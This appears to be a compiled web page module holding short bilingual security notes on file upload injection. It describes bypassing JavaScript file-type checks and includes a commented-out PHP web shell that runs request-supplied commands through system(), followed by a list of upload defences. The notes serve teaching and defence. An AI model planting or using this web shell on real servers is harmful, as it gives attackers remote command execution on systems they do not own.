import{t as e}from"./jsx-runtime-Cc41bMZE.js";import{t}from"./server.browser-1vc4CRSt.js";var n=e(),r={title:`File Upload Injection`,tags:[`Web`,`Security`,`FileUpload`,`Injection`,`Vulnerability`]};function i(e){return t()?`## Attack [#attack]

当使用 JS 代码限制上传文件类型时,
攻击者 disable JS in browser,
并上传 malicious code file:

\`\`\`php
// Malicious \`web shell\` code file
// <?php
//   if (isset($_REQUEST['cmd'])) {
//     $cmd = ($_REQUEST['cmd']);
//     system($cmd);
//   } else {
//     echo 'What is your bidding?';
//   }
// ?>
\`\`\`

一旦攻击者成功将 \`webShell.php\` 当成头像上传成功,
便可以在头像处执行 \`web shell\` 远程攻击.

## Protection [#protection]

对于用户上传文件:

- 隔离文件: host files on secure system.
- 禁止文件执行: \`-x\`.
- 重命名/哈希化文件: 防止攻击者找到此文件.
- 检查文件格式 (extension/\`MIME\` type/\`Content-Type\`).
- 检查文件内容.
- 检查 \`Content-Type\` header.
- 扫描文件: virus scanner.
`:null}var a=e=>[{content:`Attack`,id:`attack`},{content:`当使用 JS 代码限制上传文件类型时,
攻击者 disable JS in browser,
并上传 malicious code file:`},{content:"一旦攻击者成功将 `webShell.php` 当成头像上传成功,\n便可以在头像处执行 `web shell` 远程攻击."},{content:`Protection`,id:`protection`},{content:`对于用户上传文件:`},{content:`隔离文件: host files on secure system.`},{content:"禁止文件执行: `-x`."},{content:`重命名/哈希化文件: 防止攻击者找到此文件.`},{content:"检查文件格式 (extension/`MIME` type/`Content-Type`)."},{content:`检查文件内容.`},{content:"检查 `Content-Type` header."},{content:`扫描文件: virus scanner.`}],o=e=>[{depth:2,url:`#attack`,title:n.jsx(n.Fragment,{children:`Attack`})},{depth:2,url:`#protection`,title:n.jsx(n.Fragment,{children:`Protection`})}];function s(e){let t={code:`code`,h2:`h2`,li:`li`,p:`p`,pre:`pre`,ul:`ul`,...e.components};return n.jsxs(n.Fragment,{children:[n.jsx(t.h2,{id:`attack`,children:`Attack`}),`
`,n.jsx(t.p,{children:`当使用 JS 代码限制上传文件类型时,
攻击者 disable JS in browser,
并上传 malicious code file:`}),`
`,n.jsx(n.Fragment,{children:n.jsx(t.pre,{className:`shiki shiki-themes github-light github-dark`,style:{"--shiki-dark":`#e1e4e8`,"--shiki-light":`#24292e`,"--shiki-dark-bg":`#24292e`,"--shiki-light-bg":`#ffffff`},tabIndex:`0`,icon:`<svg viewBox="0 0 24 24"><path d="M7.01 10.207h-.944l-.515 2.648h.838c.556 0 .97-.105 1.242-.314.272-.21.455-.559.55-1.049.092-.47.05-.802-.124-.995-.175-.193-.523-.29-1.047-.29zM12 5.688C5.373 5.688 0 8.514 0 12s5.373 6.313 12 6.313S24 15.486 24 12c0-3.486-5.373-6.312-12-6.312zm-3.26 7.451c-.261.25-.575.438-.917.551-.336.108-.765.164-1.285.164H5.357l-.327 1.681H3.652l1.23-6.326h2.65c.797 0 1.378.209 1.744.628.366.418.476 1.002.33 1.752a2.836 2.836 0 0 1-.305.847c-.143.255-.33.49-.561.703zm4.024.715l.543-2.799c.063-.318.039-.536-.068-.651-.107-.116-.336-.174-.687-.174H11.46l-.704 3.625H9.388l1.23-6.327h1.367l-.327 1.682h1.218c.767 0 1.295.134 1.586.401s.378.7.263 1.299l-.572 2.944h-1.389zm7.597-2.265a2.782 2.782 0 0 1-.305.847c-.143.255-.33.49-.561.703a2.44 2.44 0 0 1-.917.551c-.336.108-.765.164-1.286.164h-1.18l-.327 1.682h-1.378l1.23-6.326h2.649c.797 0 1.378.209 1.744.628.366.417.477 1.001.331 1.751zM17.766 10.207h-.943l-.516 2.648h.838c.557 0 .971-.105 1.242-.314.272-.21.455-.559.551-1.049.092-.47.049-.802-.125-.995s-.524-.29-1.047-.29z" fill="currentColor" /></svg>`,children:n.jsx(t.code,{dangerouslySetInnerHTML:{__html:`<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">// Malicious \`web shell\` code file</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">// &lt;?php</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">//   if (isset($_REQUEST[&#x27;cmd&#x27;])) {</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">//     $cmd = ($_REQUEST[&#x27;cmd&#x27;]);</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">//     system($cmd);</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">//   } else {</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">//     echo &#x27;What is your bidding?&#x27;;</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">//   }</span></span>
<span class="line"><span style="--shiki-dark:#6a737d;--shiki-light:#6a737d">// </span><span style="--shiki-dark:#f97583;--shiki-light:#d73a49">?&gt;</span></span>`}})})}),`
`,n.jsxs(t.p,{children:[`一旦攻击者成功将 `,n.jsx(t.code,{children:`webShell.php`}),` 当成头像上传成功,
便可以在头像处执行 `,n.jsx(t.code,{children:`web shell`}),` 远程攻击.`]}),`
`,n.jsx(t.h2,{id:`protection`,children:`Protection`}),`
`,n.jsx(t.p,{children:`对于用户上传文件:`}),`
`,n.jsxs(t.ul,{children:[`
`,n.jsx(t.li,{children:`隔离文件: host files on secure system.`}),`
`,n.jsxs(t.li,{children:[`禁止文件执行: `,n.jsx(t.code,{children:`-x`}),`.`]}),`
`,n.jsx(t.li,{children:`重命名/哈希化文件: 防止攻击者找到此文件.`}),`
`,n.jsxs(t.li,{children:[`检查文件格式 (extension/`,n.jsx(t.code,{children:`MIME`}),` type/`,n.jsx(t.code,{children:`Content-Type`}),`).`]}),`
`,n.jsx(t.li,{children:`检查文件内容.`}),`
`,n.jsxs(t.li,{children:[`检查 `,n.jsx(t.code,{children:`Content-Type`}),` header.`]}),`
`,n.jsx(t.li,{children:`扫描文件: virus scanner.`}),`
`]})]})}function c(e={}){let{wrapper:t}=e.components||{};return t?n.jsx(t,{...e,children:n.jsx(s,{...e})}):s(e)}var l=new Date(1798796683e3);export{i as _markdown,c as default,r as frontmatter,l as lastModified,a as structuredData,o as toc};